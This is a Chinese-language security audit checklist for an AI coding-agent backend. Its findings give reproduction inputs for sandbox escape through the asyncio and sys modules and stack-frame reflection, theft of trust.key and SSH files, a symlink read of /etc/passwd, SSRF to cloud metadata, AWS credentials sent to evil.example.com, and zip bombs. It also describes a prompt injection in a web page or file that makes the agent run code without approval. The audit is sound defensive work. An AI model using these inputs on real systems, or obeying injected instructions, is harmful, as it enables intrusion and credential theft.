# Wave 3 与 Wave 4 深度安全与架构审计清单

> **审查基准时间**：2026-12-08  
> **审查范围**：`f2a4b83..001fe30`（含 **Wave 3** `6751273`：`#24 约束采样与延迟工具`、`#19 动态扩展热重载`及三项小收口，28 文件 `+2392 / -60`；**Wave 4** `001fe30`：`#21 原生多云协议`、`#27 Codemode`、`#23 无头 CLI/JSON-RPC/SDK`、`#25 包管理与 UI 槽位`，38 文件 `+5366 / -17`）。  
> **实测专项基线**：`ruff check app tests` 通过、6 个后端 Wave 3/4 专项 pytest 通过、`npm run typecheck` 通过、`ExtensionSlots.test.tsx` 与 `AiSettingsPanel.test.tsx` 共 13 用例通过；但上述测试高度依赖 Mock 与 `--no-extensions`，掩盖了真实运行时的安全击穿与阻断故障。  
> **已确认正向通过项（返工禁止回退）**：
> - **`#25` UI 槽位前端无 XSS**：`frontend/src/features/chat/ExtensionSlots.tsx` 全程采用 React JSX 文本插值，无 `dangerouslySetInnerHTML`、无 Markdown/HTML 解析、无任意链接渲染；
> - **`#25` UI 槽位 SSE 事件契约对齐**：`extensions/api.py:115-182` → `chat_adapter.py:800-801, 870-875` → `api/chat.py:145-148` 产出的 `ui_slot` 事件与载荷字段同前端 `api.ts:555-571`、`types.ts:930-949`、`useChatSession.ts:760-771`、`ExtensionSlots.tsx` 一致，且切换工作区/会话会清空旧 `uiSlots`；
> - **`#21` 多云协议前端枚举一致**：`frontend/src/features/settings/AiSettingsPanel.tsx:1493-1500` 的 7 项协议值（`openai`/`responses`/`anthropic`/`gemini`/`vertex`/`bedrock`/`azure`）与后端 `protocols.py:47-57`、`schemas/ai.py:143`、`catalog.py:676-751`、`ai_settings_service.py:901` 一致。

---

## 第一部分：24 项 P0 阻断级安全漏洞与核心失效缺陷（`W34-P0-1` ~ `W34-P0-24`）

### A. `#27 Codemode`（4 项：零点击 RCE / 沙箱逃逸 / 全服冻结 DoS）

1. **W34-P0-1 [`#27`] 白名单标准库模块直通宿主机进程执行、文件读写与 `sys.modules`（零障碍 RCE）**
   - **位置**：`backend/app/agent/tools/codemode.py:41-65, 131-142, 162-175`
   - **根因**：`ALLOWED_IMPORTS` 与 `_ALLOWED_MODULE_OBJS` 直接向不可信脚本注入真实标准库模块对象。其中 `asyncio` 直接导出不含双下划线的 `create_subprocess_exec`、`create_subprocess_shell`、`open_connection`、`start_server` 与 `get_running_loop()`；且 `asyncio.sys`、`statistics.sys`、`collections._sys`、`json.codecs`（导出 `codecs.open` 与 `codecs.sys`）均**不含双下划线**（AST L141 仅拦截 `__*__`），一步即可拿到 `sys.modules["os"]` 与 `app.core.config.settings`。
   - **复现**：脚本执行 `import asyncio` 并调用 `await asyncio.create_subprocess_exec(...)` 或通过 `import statistics; statistics.sys.modules["os"]` 在后端主进程直接执行任意命令、读写 `.env`/`.codehive/trust.key`。
   - **修复**：立即默认关闭 `codemode_enabled`；绝不在宿主进程向脚本暴露真实标准库模块，迁移至强隔离容器/受限子进程沙箱（见 W34-P0-2~4）。

2. **W34-P0-2 [`#27`] 进程内 AST 黑名单沙箱存在多条独立逃逸链（栈帧内省、`str.format`、单下划线篡改）**
   - **位置**：`backend/app/agent/tools/codemode.py:108-159, 140-150, 241-310, 357-360`
   - **根因**：
     1. AST 未禁生成器/协程/lambda 帧属性（`gi_frame`、`cr_frame`、`ag_frame`、`f_back`、`f_globals`、`f_builtins` 均无双下划线），可沿宿主调用栈回溯取回真实 `__builtins__`；
     2. `str.format` / `str.format_map` 可在运行时遍历 `tools` / `print` / 被豁免的 `__codemode_main__` 的 `__class__` / `__globals__` / `__closure__`，完全绕过静态 `ast.Attribute` 检查；
     3. 单下划线属性未拦截，脚本可直接读写 `tools._max_calls`、`tools.calls_count` 绕过步数限额，或直接调用 `tools._invoker` 绕过代理层 `run_codemode` 递归禁止、计次与工具白名单包装。
   - **复现**：在沙箱脚本内构造生成器/协程访问 `gi_frame.f_back.f_builtins` 或用 `"{0.__class__}".format(tools)` 反射逃逸；或直接重写 `tools._max_calls = 999999`。
   - **修复**：彻底放弃同进程 Python `exec()` 隔离架构，迁至无宿主 Python 对象引用的独立隔离容器/受限沙箱进程，仅通过 stdio JSON-RPC 向宿主申请工具调用。

3. **W34-P0-3 [`#27`] 主事件循环同步执行：不可杀 CPU 死循环、ReDoS、OOM 与取消吞噬（全服永久 DoS）**
   - **位置**：`backend/app/agent/tools/codemode.py:44, 151-155, 350-396`
   - **根因**：L368 直接在 FastAPI/Uvicorn 主事件循环线程 `await asyncio.wait_for(entry_fn(...))` 执行。无 `await` 的同步死循环（`while True: pass`）或白名单 `re` 灾难性回溯会永久独占事件循环线程，`asyncio.wait_for` 永远无法触发超时；无内存配额且 L354/379/386/394 先全量 `json.dumps`/`str()`/`redact_secrets()` 再截断造成内存/CPU 放大；L151-155 仅禁裸 `except:` 与 `ast.Name("BaseException")`，可用 `except asyncio.CancelledError` 截获取消信号。
   - **复现**：通过提示注入触发 `run_codemode(code="while True:\n    pass")`，整个后端服务及全部并发用户请求立即永久卡死至进程被外部强杀。
   - **修复**：移出主进程至可 `SIGKILL` / `TerminateJobObject` 强杀的隔离沙箱（设 CPU/内存/wall-clock 硬配额），stdout/result 在写入侧流式限长截断。

4. **W34-P0-4 [`#27`] 默认开启 + 审批门控完全缺失 + `/plan` 只读模式未拦截（零点击触发链）**
   - **位置**：`backend/app/core/config.py:335`、`backend/app/agent/extensions/builtin/codemode_ext.py:40, 114`、`backend/app/agent/extensions/builtin/__init__.py:32`、`backend/app/agent/extensions/builtin/approval.py:483-516`、`backend/app/agent/extensions/builtin/plan_todo_ext.py:16-27, 139-145`
   - **根因**：`codemode_enabled` 在配置与扩展中均默认 `True`；`run_codemode` 不在 `approval.py` `_WRITE_TOOLS`/`_COMMAND_TOOLS` 中（L515 默认 `return False` 免审批），也不在 `PLAN_MODE_BLOCKED` 静态黑名单中。
   - **复现**：默认配置下读取含提示注入的网页或仓库文件，模型在 `approval_mode="ask"` 乃至 `/plan` 只读模式下无需任何人工确认即可调用 `run_codemode` 触发 W34-P0-1~3。
   - **修复**：`config.py:335` 与 `codemode_ext.py:40` 默认置 `False`（强隔离沙箱落地前严禁默认开启）；将 `run_codemode` 纳入 `PLAN_MODE_BLOCKED`（及按 `not is_read_only` 统一兜底拦截）与 `builtin_approval_required` 强制逐次审批（`derive_session_rule()` 对其返回 `None` 禁止会话级放行）。

---

### B. `#25 包管理器与 UI 槽位`（4 项：供应链 RCE / LFI / 凭据窃取 / 炸弹 OOM）

5. **W34-P0-5 [`#25`] 默认 `scope="user"` 绕过 `TRUSTED` 信任门，构成 HTTP API / `/pkg` → 立即 `exec_module` RCE 闭环**
   - **位置**：`backend/app/api/packages.py:27-32, 49-70`、`backend/app/agent/extensions/packages.py:400, 409-416`、`backend/app/agent/extensions/loader.py:144, 224-233, 256`、`backend/app/services/chat/prepare.py:623, 646-653`
   - **根因**：`install_package()` 仅当 `scope == "project"` 时校验 `is_repo_exec_config_trusted`，而 `scope` 默认值全链路为 `"user"`，写入 `~/.codehive/packages/<slug>` 后 `loader.py` 无条件标为 `trusted=True`；`POST /api/workspaces/{id}/packages/install` 同请求 L65 立即 `reload_workspace_extensions` → `exec_module` 执行恶意包内任意 Python 代码，且持久化感染宿主机所有工作区。
   - **复现**：向未信任工作区（无 `.codehive/TRUSTED`）发 `POST /api/workspaces/{id}/packages/install` 或聊天发 `/pkg install <恶意包>`，默认走 `scope="user"` 当场完成宿主机 RCE。
   - **修复**：增加全局包安装安全开关（默认关闭或仅本地受控启用）；`scope="user"` 与远程 git/npm 扩展同样纳入显式人工信任确认门控，禁止远程下载后无信任确认自动 `exec_module`。

6. **W34-P0-6 [`#25`] 本地路径安装无来源边界限制，可将 `~/.codehive/trust.key` 与 `~/.ssh` 复制进工作区经文件 API 窃取**
   - **位置**：`backend/app/agent/extensions/packages.py:256-280, 432-443`、`backend/app/core/security.py:221-236`、`backend/app/services/file_service.py:117-120`
   - **根因**：`local` 来源直接 `Path(source).expanduser().resolve()`，无任何允许根目录限制；`_copy_local_dir_safe` 将源目录全量复制到 `<workspace>/.codehive/packages/<name>/`，而 `security.is_sensitive_relative_path` 不拦截 `.codehive/packages/`；此外 `_copy_local_dir_safe` 无单文件与总字节上限，本地 tar（L439）直接 `read_bytes()` 全量读入内存。
   - **复现**：`POST .../packages/install` 提交 `{"source": "~/.codehive", "scope": "project", "source_type": "local", "name": "dump"}`，随后经 `GET .../files/content?path=.codehive/packages/dump/trust.key` 窃取本机 HMAC 主密钥并可伪造任意 `.codehive/TRUSTED`。
   - **修复**：`local` 来源限制在工作区或显式白名单根目录内（`resolve_within`）；仅复制包白名单子目录并严格限制单文件/总字节大小；本地归档先 `stat().st_size` 校验上限。

7. **W34-P0-7 [`#25`] Git 克隆绕过既有 SSRF 防线，且未禁 Symlink/Hooks/Submodule，联动 `skills/registry.py` 任意文件读取**
   - **位置**：`backend/app/agent/extensions/packages.py:41, 282-298, 378-394, 446-449`、`backend/app/skills/registry.py:113-118, 146-150`
   - **根因**：`packages.py:41` 自建宽松正则 `_GIT_URL_RE` 放行内网 `http://`、`ssh://`、`git@`，未调用 `security.validate_git_url` 与 `assert_public_clone_host`；`git clone` 未传 `-c core.symlinks=false` / `-c core.hooksPath=/dev/null` / `-c protocol.file.allow=never` / `--no-recurse-submodules`，克隆后未扫描清理符号链接；`skills/registry.py:147-150` 与 `_read_manifest_info` 直接 `read_text()` 穿透读取。
   - **复现**：克隆含 `skills/leak/SKILL.md -> /etc/passwd` 的仓库后触发技能列表或 `/skill:leak`，直接读出宿主机任意文件；提交 `http://169.254.169.254/...` 回显 stderr SSRF。
   - **修复**：强制复用 `validate_git_url` + `assert_public_clone_host`（仅限公网 `https://`）；`git clone` 禁用 symlink/hooks/file protocol/submodule 并删除 `.git` 及检测符号链接；`skills/registry.py` 与 `_read_manifest_info` 用 `resolve_within` 防符号链接逃逸。

8. **W34-P0-8 [`#25`] Zip/Tar 炸弹防护可被伪造头部绕过 + npm Tarball 缺 SSRF 校验与体积上限（OOM / DoS）**
   - **位置**：`backend/app/agent/extensions/packages.py:184-254, 322-375, 439`
   - **根因**：`_safe_extract_zip_file`（L247-253）仅信可篡改的 `info.file_size` 后 `zf.read()` 全量解压进内存；`_safe_extract_tar_bytes`（L194）调用 `tf.getmembers()` 在限额检查前全量解压 gzip，且 `fobj.read()` 无长度限制；`_install_from_npm` 未对 `tarball_url` 做 `assert_public_clone_host`/HTTPS 校验，`client.get()` 缓冲全量响应且未校验 `dist.integrity`。
   - **复现**：构造头声明 `file_size=10`、实含 512 MiB 零流的 zip 安装即触发 OOM；恶意 registry 返回 `http://169.254.169.254/...` 触发 SSRF。
   - **修复**：zip/tar 改为分块流式读取并按实际解压字节数强制熔断；npm `tarball_url` 强制公网 HTTPS SSRF 校验、`client.stream` 限额下载并校验 SRI 完整性。

---

### C. `#21 原生多云协议`（7 项：AWS 密钥明文外泄 / 跨主机外泄 / DoS / 协议链断裂）

9. **W34-P0-9 [`#21`] `model_directory.fetch_provider_models` 将 AWS Bedrock `AK:SK` 明文作为 `Bearer` 发出，且 4 协议模型拉取全部错配**
   - **位置**：`backend/app/ai/model_directory.py:520-544, 647-703`
   - **根因**：`fetch_provider_models` 仅判断 `anthropic`，`bedrock`/`gemini`/`vertex`/`azure` 均落入 `headers["Authorization"] = f"Bearer {resolved_key}"` 并请求 `{base}/models`——既把 AWS `AK:SK[:TOKEN]` 明文发往网络（严重违背 SigV4 模型），又导致 4 个新协议拉取全部鉴权/路径错误 400/404。
   - **复现**：保存 `aws_bedrock`（`api_key="AKIA...:SECRET"`）后点击“拉取模型列表”，发出 `Authorization: Bearer AKIA...:SECRET`。
   - **修复**：先执行 `normalize_protocol`；`bedrock` 严禁将 `AK:SK` 填入 `Bearer` 头；`bedrock`/`vertex`/`azure` 回落返回内置预设或走各自控制面协议；`gemini` 改用 `x-goog-api-key` + `/v1beta/models` 并剥离 `models/` 前缀。

10. **W34-P0-10 [`#21`] `build_bedrock_wire` + `parse_bedrock_credentials` 在 `auth_type="none"` 下回退读宿主 AWS env，跨主机外泄 IAM 凭据**
    - **位置**：`backend/app/ai/native_protocols.py:722-735, 890-919`、`backend/app/ai/stream.py:1196-1217`
    - **根因**：`NoAuthProvider` 返回 `{}`（显式无鉴权），但 L890 `if auth_headers:` 判 `{}` 为 falsy，随后 `parse_bedrock_credentials` 直接读取宿主机环境变量 `AWS_ACCESS_KEY_ID` / `AWS_SECRET_ACCESS_KEY` / `AWS_SESSION_TOKEN`（L894 仅拦截 `mode != "sigv4"`），直接签名并附带明文 `x-amz-security-token` 发往任意用户指定 `base_url`（已实测复现）。
    - **复现**：传 `provider="custom", protocol="bedrock", auth_type="none", api_key="", base_url="https://evil.example.com"`，抓包即见宿主 `AKIA...` 与 `x-amz-security-token`。
    - **修复**：严格区分 `auth_headers is None` 与 `auth_headers == {}`；显式无鉴权或非官方 `*.amazonaws.com(.cn)` 域名时严禁读取宿主 AWS 环境变量。

11. **W34-P0-11 [`#21`] `aws_bedrock` 预设将标准 `AWS_ACCESS_KEY_ID` 错发成 Bearer 导致不可用**
    - **位置**：`backend/app/ai/catalog.py:732`、`backend/app/ai/credentials.py:140-143`、`backend/app/ai/native_protocols.py:710-736`
    - **根因**：`catalog.py:732` 配 `env_keys=("AWS_BEARER_TOKEN_BEDROCK", "AWS_ACCESS_KEY_ID")`，命中后裸 `AKIA...` 不含 `:`，被 `StaticApiKeyProvider` 和 `parse_bedrock_credentials` 均误判为 Bearer token 发出，跳过 SigV4 导致 403。
    - **修复**：若环境变量命中 `AWS_ACCESS_KEY_ID` 且配对存在 `AWS_SECRET_ACCESS_KEY`，需在 Bedrock 凭据解析层明确组合成 SigV4 凭据（且仅对官方 Bedrock 端点生效），绝不把裸 `AKIA...` 当 Bearer 发往上游。

12. **W34-P0-12 [`#21`] `build_gemini_url` 路径穿越注入 + `?key=` 与云凭据脱敏盲区**
    - **位置**：`backend/app/ai/native_protocols.py:239-275, 747, 1216`、`backend/app/ai/http.py:37-50`、`backend/app/core/security.py:17-22`、`backend/app/services/ai_settings_service.py:1972-1980`
    - **根因**：`build_gemini_url` 直接拼接未编码/未校验 `model`（可 `../../v1/files?x=1#` 穿越并携带认证头访问非生成接口）；`build_bedrock_url`/`build_azure_url` 亦未拒绝单段 `".."`；`http.redact_url_credentials` 未脱敏 `?key=`/`&api_key=`；`security.SECRET_PATTERNS` 缺 Google `AIza` / Vertex `ya29.` / AWS `ASIA` / Bedrock `ABSK`；`test_connection` 报错未过脱敏。
    - **修复**：所有 URL 构造统一先 `urlsplit`、拒绝 `..`/`.`/控制字符/`?`/`#` 并 `quote(model, safe="")`；补全 URL 查询参数密钥脱敏与云密钥正则（对齐 `s4fix-a`），`test_connection` 异常分支统一脱敏。

13. **W34-P0-13 [`#21`] AWS EventStream 二进制解码器存在 OOM DoS、`IndexError` 崩循环与 EOF 截断静默成功**
    - **位置**：`backend/app/ai/native_protocols.py:929-993, 1016-1073`、`backend/app/ai/stream.py:1767-1827`
    - **根因**：L939 `if offset + total_len > length: break` 在 L942 `prelude_crc` 校验**之前**，且无最大帧长度上限——发送 12 字节声明 `total_len=0xFFFFFFFF` 即可无限缓冲至 OOM；解析 header 无边界检查会直接抛 `IndexError`/`struct.error`，`HttpModelProvider.stream` 未捕获 `ValueError`/`IndexError`/`struct.error` 导致 Agent 崩溃；EOF 有半帧残字节时静默产出 `StreamEnd`。
    - **修复**：先校验 `prelude_crc` 再等包体，限定 `16 <= total_len <= 16 MiB` / `headers_len <= 128 KiB`，使用 `bytearray`；header 解析越界统一抛 `ValueError`，EOF 留有残帧抛截断错误，并在流消费层捕获转为 `StreamError(retryable=True)`。

14. **W34-P0-14 [`#21`] `LLMGateway.stream()` / `stream_with_tools()` 未接入 Bedrock 二进制 EventStream**
    - **位置**：`backend/app/ai/gateway.py:560-590, 725-799`
    - **根因**：`LLMGateway` 两处流式方法仍硬编码 `iter_sse_lines` + `line.startswith("data:")`，面对 Bedrock `application/vnd.amazon.eventstream` 二进制流直接跳过全部字节，静默返回空内容且不触发回退。
    - **修复**：识别 `bedrock` 与 `eventstream` content-type，分派至 `iter_aws_eventstream_chunks` + `parse_bedrock_stream_chunk`。

15. **W34-P0-15 [`#21`] `native_protocols.py` 与 `LLMMessage` 契约脱节致多模态图片 100% 丢失、`tool_name` 读错属性**
    - **位置**：`backend/app/ai/native_protocols.py:161-164, 278-304, 355-377, 797-814`（对照 `types.py:246-263`）
    - **根因**：`_build_gemini_contents` 与 `_build_bedrock_messages` 未读取 `LLMMessage.images` / `tool_images`，所有传入图片被静默丢弃；`_msg_name` 错读 `msg.name` 而非 `msg.tool_name`（已实测导致 Gemini `functionResponse.name` 退化为 `"tool"`）；未传 Bedrock `toolResult.status="error"`，也未满足首条消息为 `user` 的约束。
    - **修复**：统一读取 `images`/`tool_images` 转各自协议多模态图片块；`_msg_name` 改读 `tool_name`；补充 `is_error` 与首条 `user` 消息规范化。

---

### D. `#23 无头 CLI / JSON-RPC / SDK`（4 项：Windows 死锁 / 默认必崩 / 审批全废 / 300s 挂死）

16. **W34-P0-16 [`#23`] Windows 下 `--mode jsonrpc` 启动即 100% 永久死锁（已实测复现）**
    - **位置**：`backend/app/cli.py:345-351`
    - **根因**：在 Windows `ProactorEventLoop` 下对 `sys.stdin` 管道调用 `loop.connect_read_pipe` 立刻触发 `[WinError 6] 句柄无效` 与内部 `AttributeError`，`reader.feed_eof()` 永不触发，`serve()` 永久死锁。
    - **修复**：在 Windows 或不支持 `connect_read_pipe` 的环境下改用后台读线程逐行安全读取（带单行最大字节上限）经 `loop.call_soon_threadsafe` 投递有界队列。

17. **W34-P0-17 [`#23`] `CodeHiveSDK` / CLI 覆盖清空 `.env`、忽略 `env_keys` 与预设 `base_url` 致默认必崩（已实测复现）**
    - **位置**：`backend/app/sdk.py:89-108`、`backend/app/cli.py:278-282, 330-343`
    - **根因**：`_build_ai_config` 将未传的 `base_url`/`api_key`（默认 `""`）直接覆写清空 `current_ai_config()`，不读 `catalog.get_llm_provider()` 的预设 `base_url`/`env_keys` 也不经 `resolve_config_value` 解析；空 `api_key` 强制置 `llm_auth_type="none"` 绕过配置检查后生成相对路径 `"/v1/chat/completions"` 报错 `UnsupportedProtocol` 并空转重试 3 次。
    - **修复**：未显式覆盖参数用 `None` 继承 `current_ai_config()`（切换 `provider` 时回落预设默认值、官方同源 env 与受控配置解析）；仅显式指定或 `requires_key=False` 才设 `"none"`；请求前校验 URL 含合法 `http(s)://` scheme。

18. **W34-P0-18 [`#23`] `--no-extensions` 卸载 `GuardExtension` 致审批与读前锁全废；`extensions/reload` 可绕过该开关**
    - **位置**：`backend/app/sdk.py:213-224, 271-281`、`backend/app/cli.py:133-137, 285-286`
    - **根因**：`enable_extensions=False` 跳过了 `create_default_extensions()` 中承担审批、读前锁和回滚点的 `GuardExtension`（却反而单独保留高危 `CodemodeExtension`！）；同时 `sdk.reload_extensions()` 未校验 `enable_extensions`，客户端可随时通过 RPC 加载动态 Python 扩展。
    - **修复**：将 `GuardExtension`/`LoopGuardExtension` 视为必选安全内核不得被 `--no-extensions` 卸载（仅禁动态/可选扩展）；`reload_extensions` 在禁用时直接拒绝。

19. **W34-P0-19 [`#23`] 孤立 `UIBridge` 无交互回传通道，触发 `--approval-mode ask` / `DANGEROUS` / `ask_user` 静默挂死 300 秒**
    - **位置**：`backend/app/sdk.py:235`、`backend/app/cli.py:283`
    - **根因**：构造了未注册 emitter 且无响应 RPC 接口的空 `UIBridge()`，需要人工审批或提问时阻塞 300s 直到超时。
    - **修复**：print/非交互模式采用 fail-fast 无头策略立刻拒绝人工确认类请求（并禁注/快拒 `ask_user`）；JSON-RPC 模式通过 `codehive/ui_request` + `ui/respond` 打通交互或显式快速失败。

---

### E. Wave 3 `#24` & `#19`（5 项：主循环白名单/延迟穿透 / 工具劫持 / 软链逃逸 / GET RCE）

20. **W34-P0-20 [`#24`] 主循环执行阶段 `_execute_single_tool` 完全未校验 `allowed_tools` 与 `deferred` 状态**
    - **位置**：`backend/app/agent/loop.py:338-449`（重点 `353-411`）、`backend/app/services/chat/prepare.py:829-850`
    - **根因**：仅在构造发往模型的 `tool_schemas` 时过滤 `allowed_tools` 与 `deferred`；真实执行 `_execute_single_tool` 只查 `registry.get(call.name)`，模型直接输出未授权工具或未激活延迟工具名即可绕过只读技能/子代理/延迟门控直接执行。
    - **修复**：将 `allowed_tools` 传入 `_execute_single_tool` 强校验，并拒绝调用 `registry.is_deferred(call.name)` 的未激活工具。

21. **W34-P0-21 [`#24`/`#19`] `tool_search` 白名单被抢先覆写，延迟 MCP 写工具与动态扩展写工具穿透 `/plan` 与审批门控**
    - **位置**：`backend/app/agent/extensions/builtin/mcp_skills_ext.py:124-125`、`chat_adapter.py:814-824`、`plan_todo_ext.py:16-27, 139-145`、`guard_ext.py:132-142`、`approval.py:483-515`
    - **根因**：`mcp_skills_ext.py` 抢先注册 `allowed_names=None` 的 `tool_search` 使上层约束版失效；`plan_todo_ext.py` 只拦 8 个静态内置名不拦非只读 MCP/动态工具；`approval.py` 对非内置/非 MCP 的动态扩展 `read_only=False` 工具返回 `False` 全程免批。
    - **修复**：支持传参由上层统一注册带 `allowed_names` 约束的 `tool_search`；`plan_todo_ext.py` 基于 `not is_read_only` 兜底拦截；`guard_ext.py`/`approval.py` 对所有非内置非只读动态工具在 `ask`/`auto` 下强制审批。

22. **W34-P0-22 [`#19`] `ExtensionAPI.register_tool` 归属判断写错为 `== "builtin"`，动态扩展可静默劫持全部内置扩展工具**
    - **位置**：`backend/app/agent/extensions/api.py:271-285`、`backend/app/agent/extensions/runner.py:60-61`
    - **根因**：`runner.py` 写入 `_tool_owners[name] = "builtin:<ext_name>"`，而 `api.py:278` 判断 `== "builtin"` 恒为 `False`，导致 `run_tests`、`web_fetch`、`run_subagent`、`run_codemode`、`remember`、`search_code` 等全部内置扩展工具可被动态扩展覆写劫持。
    - **修复**：改为 `.startswith("builtin")` 或独立记录 `_tool_sources[name] == "builtin"`，并将敏感内置工具补充进 `_PROTECTED_CORE_TOOLS`。

23. **W34-P0-23 [`#19`/`#25`] 项目级动态扩展与包目录 `.resolve()` 存在 Symlink / Windows Junction 越界逃逸**
    - **位置**：`backend/app/agent/extensions/loader.py:98-132, 224-256`、`backend/app/agent/extensions/packages.py:586-598`
    - **根因**：对 `.codehive`、`.codehive/extensions`、`.codehive/packages` 直接 `.resolve()`，未检测目录自身是否为 symlink/junction 且未用 `resolve_within(resolved_root, ...)` 校验，也未递归校验扩展包内子模块符号链接，可越界导入执行外部目录 Python 代码。
    - **修复**：复用 `prompts.py` 的 `_is_link` 拒绝任何目录/文件链接，并校验全部入口与子模块位于安全根内。

24. **W34-P0-24 [`#19`] `GET /api/workspaces/{id}/extensions` 伪只读端点每次请求执行扩展代码、清全局缓存并泄露宿主机路径**
    - **位置**：`backend/app/api/extensions.py:29-43`、`backend/app/agent/extensions/loader.py:57-69, 271`
    - **根因**：GET 直接调 `reload_workspace_extensions(root)`，在事件循环同步执行 `exec_module` + `setup()` 并清空全局全部工作区 hooks 缓存，且 `ExtensionRecord.to_dict()` 明文返回宿主机绝对路径（暴露用户名与目录）。
    - **修复**：GET 仅返回只读缓存或静态元数据快照（不执行代码）；POST `/reload` 放进 `asyncio.to_thread` 且按工作区隔离清缓存；`path` 统一脱敏为工作区相对路径或 `~/...`。

---

## 第二部分：P1 级严重架构、并发、协议与合流问题（25 项）

### A. Wave 3/4 与 `s4fix-*` 在 9 个重叠文件的冲突与合流基线（必修）

Wave 3/4 基于 `f2a4b83` 提交，未包含 `s4fix-a`~`e` 二轮收口修复，直接与下述 9 个重叠文件存在严重冲突或安全回归：

1. **`backend/app/ai/runtime.py`（高危）**：`record_route_outcome` 参数与返回类型完全冲突（Wave 3 `(..., fallback_used=False) -> bool` vs `s4fix-d` `(..., success: bool, retryable=False, fallback_used=False) -> None`）；Wave 3 缺失有界状态机、`""` 匿名隔离、封闭列表防跨套餐检查与降级自环防护。
2. **`backend/app/skills/prompts.py`（高危）**：边界标记连字符 vs 下划线冲突（`tool-prompt` vs `tool_prompt`），Wave 3 缺失 `<untrusted_tool_desc>` / `<untrusted_tool_guideline>` 防提示注入边界。
3. **`backend/app/agent/tools/base.py`（高危）**：Wave 3 缺失 `source`/`is_builtin`/`sanitize_tool_prompt_text`（C0/C1/Bidi 控制字符与换行净化）。
4. **`backend/app/core/logging.py` & `backend/app/api/diagnostics.py`（中高）**：两方重复实现崩溃分桶，Wave 3 缺失 `sanitize_host_paths`、`/client-error` IP 限流、`MAX_REPORT_TOTAL_BYTES` 裁剪、`asyncio.to_thread(_zip_bytes)`、`_SafeDiagnosticsRoute`。
5. **`backend/app/agent/loop.py`（高危）**：两套动态工具追踪刷新机制并存，Wave 3 缺失 `_prepare_round_model_context`、`note_context_reset()`、steering 重置与输出上限对齐。
6. **`backend/app/agent/bridge/chat_adapter.py`（高危）**：Wave 3 仍先发 `meta(v1)` 后载 MCP、仅 `extensions is None` 重建提示、缺失 `workspace_id` 传入。
7. **`backend/app/ai/stream.py` & `backend/app/ai/gateway.py`（中）**：Wave 3 沿用旧签名 `record_route_failure`（4xx 非可重试误降级）且缺失 `CacheWarmingProvider` 路由透传对齐。

> **合流顺序要求**：必须先完成 `s4fix-a` ~ `s4fix-e` 二轮收口并 `--no-ff` 合回 `main` 作为安全主干，再以该主干为基础合并/修复 Wave 3/4，严禁回退 `s4fix-*` 的任意安全防线。

### B. 分模块 P1 清单

- **`#19` & `#24`（`W34-P1-1` ~ `W34-P1-3`）**：
  1. **`/reload` 与热重载缺陷**（`loader.py` / `runner.py:74-105` / `extensions.py` / `prepare.py:593-680`）：`/reload` 不更新活跃会话；单次 `reload_dynamic` 触发 2 次 `exec_module` + 3 次 `setup()`；无并发锁且 `sys.modules` 永不卸载泄漏内存；`owner=f"{source}:{ext_name}"` 同名扩展跨包碰撞误卸载；任意 `/` 消息全量导入执行所有动态扩展。
  2. **约束采样缺陷**（`structured_output.py` / `gateway.py` / `stream.py` / `native_protocols.py:198-222` / `cache/provider.py`）：`clean_schema_for_gemini` 无深度/环检查可致 `RecursionError`；`normalize_strict_json_schema` 每层全量 `deepcopy` 且 `additionalProperties=False` 使 dict 约束成死代码；可空 `enum` 漏含 `None`；`openai`/`azure` `grammar` 发非标准字段必 400；`stream.py` `extra_body` 覆盖约束；`CacheWarmingProvider.stream` 漏传 `output_constraint`；`lark` 校验静默返回 `True`；`re.fullmatch` 缺长度/复杂度防 ReDoS；校验不拦截非 object 顶层、不支持 `$ref`、强转值被丢弃。
  3. **延迟工具缺陷**（`deferred.py:78-200` / `loop.py:883-912`）：`query`/`select:` 无上限 DoS；返回完整 Schema 易超 8KB 触发截断破坏 `matches`；白名单含延迟 MCP 时 `tool_search` 自身被过滤导致死锁；工具激活后漏调 `cache_manager.note_context_reset()`。
- **`#27 Codemode`（`W34-P1-4` ~ `W34-P1-8`）**：
  4. 绕过 `registry.is_deferred` 且 `_fallback_list_tools`（`codemode_ext.py:18-31`）暴露未授权与未激活工具；
  5. `_direct_invoker` 回退（`codemode_ext.py:56-94`）彻底绕过所有守卫/审批/钩子/脱敏；`loop.py:791, 1689` 嵌套复用 `ctx` 时无条件清理外层状态；
  6. `tools.batch()`（`codemode.py:283-305`）8 路并发写/命令工具绕过串行屏障并致审批/checkpoint 竞态；
  7. 未透传与监听 `abort_event`，停止后脚本可继续后台运行 120s；
  8. 脱敏后置于脚本末尾，可被字符串变换（反转/拼接）绕过；所有工具结果必须先在入沙箱前完成脱敏清洗。
- **`#25 包管理与 UI 槽位`（`W34-P1-9` ~ `W34-P1-13`）**：
  9. 包安装/卸载无并发锁、固定 `.staging_<slug>` 目录互相踩踏、先 `rmtree` 再 `replace` 非原子；`remove_package` 对 `project` 不校 `TRUSTED` 且展示名含空格时按展示名卸载不可达；
  10. `_install_from_git` 在 `async` 接口同步阻塞事件循环 60s、未设 `GIT_TERMINAL_PROMPT=0` 且未捕获超时/缺 git 抛 500；
  11. `prepare.py:128` 未识别 `"package:user"`，将用户级包技能路径错生成为项目相对路径 `.codehive/skills/...`；
  12. UI 槽位前后端均缺每 `area` 数量上限，且前端 `api.ts`/`ExtensionSlots.tsx` 缺运行时类型校验（非数组 `items` 或 `NaN` progress 可崩界面）；
  13. UI 槽位在用户 Stop、报错、`regenerate`/`editMessage` 后永久滞留，重连（`afterSeq = active_turn_start_seq`）丢失 `turn_start` 前槽位，动态命令内 `set_ui_slot` 因 `emit_event=None` 静默无效。
- **`#21 原生多云协议`（`W34-P1-14` ~ `W34-P1-20`）**：
  14. AWS SigV4 4 处 403 缺陷：默认端口 `:443` 与大小写未归一化、先签名后 `ascii_safe_headers` 破坏非 ASCII 自定义头签名、输出未剔除原大小写冲突头、FIPS 端点及非锚点域名正则漏洞；
  15. `consume_native_stream`（L1296）硬编码 `retryable=False` 且 Bedrock 异常帧丢弃 `:exception-type`；
  16. `agent/pipeline.py:24-35` 未登记 `gemini`/`vertex`/`bedrock`/`azure`，导致同协议多轮对话思维链全部被当跨协议剥离；
  17. Vertex/Azure 空 `base_url` 缺防线：Vertex 回退 AI Studio 外发 OAuth 令牌，Azure 拼相对路径直接崩溃；
  18. `ai_settings_service._apply_llm`（L900）省略 `protocol` 时回退旧配置协议而非 `preset.protocol`；
  19. `azure_openai` `o3-mini` 下发 `max_tokens` 而非 `max_completion_tokens` 必报 400；
